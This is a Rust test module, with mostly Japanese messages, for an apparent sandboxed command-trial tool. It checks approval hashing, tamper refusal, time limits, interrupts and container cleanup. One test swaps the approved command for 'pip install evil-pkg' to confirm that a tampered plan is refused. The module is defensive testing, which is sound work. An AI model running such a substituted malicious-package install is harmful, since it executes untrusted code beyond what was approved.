        assert!(err.contains("片付けできなかった理由") && err.contains("ネットワークが、まだ一覧にある"), "{err}");
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().error.as_deref(), Some(err.as_str()));
    }

    #[test]
    fn leftover_container_is_detected_and_reported() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().leak_on_delete = true;
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let limits = Limits { cleanup_retry_wait: Duration::ZERO, ..Limits::default() };
        let r = execute(&db, &iso, &p, &limits, &yes).unwrap();
        assert_eq!(r.cleanup, "leftover");
        let name = format!("mrtrial-{}", r.run_id.unwrap());
        assert!(r.summary().contains("残っている可能性") && r.summary().contains(&format!("container delete --force {}", name)), "{}", r.summary());
        let deletes = iso.state.lock().unwrap().calls.iter().filter(|c| c.starts_with("delete ")).count();
        assert_eq!(deletes, 2, "1 回だけ、やり直す");
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().cleanup, "leftover");
    }

    #[test]
    fn declined_or_unconfirmable_approval_creates_nothing() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let no = |_: &str| -> Result<bool> { Ok(false) };
        let r = execute(&db, &iso, &p, &Limits::default(), &no).unwrap();
        assert_eq!(r.status, "declined");
        assert!(r.summary().contains("何も実行していません"));
        // 端末でなく、承認できない（確認がエラー）
        let cant = |_: &str| -> Result<bool> { bail!("端末で実行してください") };
        assert!(execute(&db, &iso, &p, &Limits::default(), &cant).is_err());
        assert!(iso.state.lock().unwrap().calls.is_empty(), "コンテナに、何も呼んでいない");
        assert!(db.list_runs(item).unwrap().is_empty(), "記録も作らない");
    }

    #[test]
    fn tampered_plan_is_refused_after_approval() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let mut p = prepare(item, None, &entries(), &[0]).unwrap();
        p.commands[0] = vec!["pip".into(), "install".into(), "evil-pkg".into()]; // 承認の目印と食い違う
        let err = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap_err().to_string();
        assert!(err.contains("承認した内容と、実行する内容が違います"), "{err}");
        assert!(iso.state.lock().unwrap().calls.is_empty());
        assert!(db.list_runs(item).unwrap().is_empty());
    }

    #[test]
    fn total_time_limit_stops_before_the_next_command() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap();
        let limits = Limits { total: Duration::ZERO, ..Limits::default() };
        let r = execute(&db, &iso, &p, &limits, &yes).unwrap();
        assert_eq!((r.status.as_str(), r.executed, r.cleanup.as_str()), ("aborted", 0, "deleted"));
        assert!(iso.state.lock().unwrap().exec_argvs.is_empty());
    }

    #[test]
    fn output_is_kept_only_as_a_utf8_safe_tail() {
        assert_eq!(tail_chars("abc", 10), "abc");
        let long: String = "あ".repeat(50) + "END";
        let t = tail_chars(&long, 10);
        assert!(t.starts_with("…（先頭の 43 文字を省略）") && t.ends_with("あああああああEND"), "{t}");
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [FakeIsolation::ok(&"x".repeat(100))].into();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let limits = Limits { tail_chars: 20, ..Limits::default() };
        let r = execute(&db, &iso, &p, &limits, &yes).unwrap();
        let c = &db.list_run_commands(r.run_id.unwrap()).unwrap()[0];
        assert!(c.stdout_tail.contains("先頭の 80 文字を省略") && c.stdout_tail.ends_with(&"x".repeat(20)));
    }

    #[test]
    fn interrupt_stops_remaining_commands_and_still_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().interrupt_after_execs = Some(1);
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.executed, r.cleanup.as_str()), ("aborted", 1, "deleted"), "{:?}", r);
        assert!(r.error.as_ref().unwrap().contains("中断"));
        assert_eq!(iso.state.lock().unwrap().exec_argvs.len(), 1);
        // 中断の前に、すでに中断されているなら、1 つも実行しない
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().interrupt_after_execs = Some(0);
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.executed, r.cleanup.as_str()), ("aborted", 0, "deleted"));
    }

    #[test]
    fn cleanup_is_retried_once_and_a_second_try_can_succeed() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().leak_deletes_remaining = 1; // 1 回目の delete は、残してしまう
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let limits = Limits { cleanup_retry_wait: Duration::ZERO, ..Limits::default() };
        let r = execute(&db, &iso, &p, &limits, &yes).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("ok", "deleted"), "{:?}", r);
        assert!(iso.state.lock().unwrap().containers.is_empty());
        assert_eq!(iso.state.lock().unwrap().calls.iter().filter(|c| c.starts_with("delete ")).count(), 2);
        // うまくいったときは、やり直さない
        let iso2 = FakeIsolation::new();
        let r2 = execute(&db, &iso2, &p, &limits, &yes).unwrap();
        assert_eq!(r2.cleanup, "deleted");
        assert_eq!(iso2.state.lock().unwrap().calls.iter().filter(|c| c.starts_with("delete ")).count(), 1);
    }

    #[test]
    fn timeout_and_interrupt_always_end_with_stop_and_verified_removal() {
        // 時間切れ・中断のあとも、必ず、コンテナを止めて消し、一覧で確かめる（中で動くものを、残さない）
        for (label, script, interrupt) in [("時間切れ", Some(FakeIsolation::timeout()), None), ("中断", None, Some(1usize))] {
            let (db, item) = setup();
            let iso = FakeIsolation::new();
            if let Some(s) = script {
                iso.state.lock().unwrap().script = [s].into();
            }
            iso.state.lock().unwrap().interrupt_after_execs = interrupt;
            let p = prepare(item, None, &entries(), &[0, 1]).unwrap();
            let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
            assert_ne!(r.status, "ok", "{label}");
            assert_eq!(r.cleanup, "deleted", "{label}: {:?}", r);
            let st = iso.state.lock().unwrap();
            assert!(st.containers.is_empty(), "{label}");
            assert!(st.networks.is_empty(), "{label}: ネットワークも消える");
            let n = st.calls.len();
            assert!(st.calls[n - 2].starts_with("delete ") && st.calls[n - 1].starts_with("network-delete "), "{label}: 最後は片付け（コンテナ→ネットワーク）: {:?}", st.calls);
        }
    }

    #[test]
    fn warnings_are_shown_but_not_part_of_the_approval_hash() {
        let mut p = prepare(1, None, &entries(), &[0]).unwrap();
        let h = p.hash.clone();
        p.warnings.push("評価で injection の疑い（high）".into());
        assert!(approval_text(&p, "fake", true, &Limits::default()).contains("⚠ 評価で injection の疑い（high）"));
        assert_eq!(approval_hash(&p.image, &p.commands), h);
    }

    /// 要点には、判断に要るものが出て、MrTrial の確認のコマンドは出ない。全文は、目印のうしろにある
    #[test]
    fn approval_summary_shows_commands_hosts_and_warnings_only() {
        let mut p = prepare(7, None, &entries(), &[0]).unwrap().with_egress(&[egress::Tool::Pip]);
        p.warnings.push("注意の見本".into());
        let m = approval_message(&p, "fake", false, &Limits::default());
        let (summary, details) = m.split_once(DETAILS_MARK).unwrap();
        for want in [p.displays[0].as_str(), "pypi.org", "注意の見本", &p.image, "[d]"] {
            assert!(summary.contains(want), "{want}: {summary}");
        }
        assert!(!summary.contains(&p.hash) && details.contains(&p.hash), "{m}");
    }

    /// 見本の実行の要点: 段ごとの通信先（インストールは開く、動かす段は閉じる。uvx で動かすときだけ PyPI）。MrTrial の確認は出さない
    #[test]
    fn approval_summary_of_a_sample_run_states_the_network_of_each_phase() {
        use super::egress::Tool;
        let plan = crate::trial::sample::SamplePlan {
            install_index: 0, kind: crate::trial::sample::InputKind::Text,
            argv: vec!["conv".into(), "/trial/in/sample.txt".into()], help: vec!["conv".into(), "--help".into()], dist: Some("conv".into()),
        };
        let base = prepare(7, None, &entries(), &[0]).unwrap().with_sample(&plan, "/x/sample-runs".into());
        let nets = |p: &Prepared| approval_summary(p, true).lines().filter_map(|l| l.trim().strip_prefix("通信: ").map(String::from)).collect::<Vec<_>>();
        assert_eq!(nets(&base.clone().with_egress(&[Tool::Pip])), ["pypi.org, files.pythonhosted.org", "なし"]);
        let summary = approval_summary(&base, true);
        for i in base.sample.as_ref().unwrap().checks.clone() {
            assert!(!summary.lines().any(|l| l.ends_with(&format!("  {}", base.displays[i]))), "{summary}");
        }
        let mut real = base.clone();
        let last = real.commands.len() - 1;
        real.commands[last] = vec!["uvx".into(), "conv".into(), "/trial/in/sample.txt".into()];
        assert_eq!(nets(&real.with_egress(&[Tool::Pip, Tool::Uvx]))[1], "pypi.org, files.pythonhosted.org");
    }

    /// 要点から、危険の知らせが消えない: 足した引数・公開するポート・コンテナの中の Docker
    #[test]
    fn approval_summary_keeps_the_warnings_for_added_arguments_ports_and_docker() {
        let mut p = prepare(7, None, &entries(), &[0]).unwrap();
        p.serve = Some(ServeOpts { container_port: 8000, host_port: 49152 });
        p.serve_extra = vec!["--host".into(), "0.0.0.0".into()];
        let s = approval_summary(&p, true);
        assert!(s.contains("あなたが足した引数: --host 0.0.0.0") && s.contains("127.0.0.1:49152"), "{s}");
        p.image = DOCKER_IMAGE.to_string();
        let s = approval_summary(&p, true);
        assert!(s.contains("Docker を動かします（VM の中の権限は広げます）"), "{s}");
    }
}
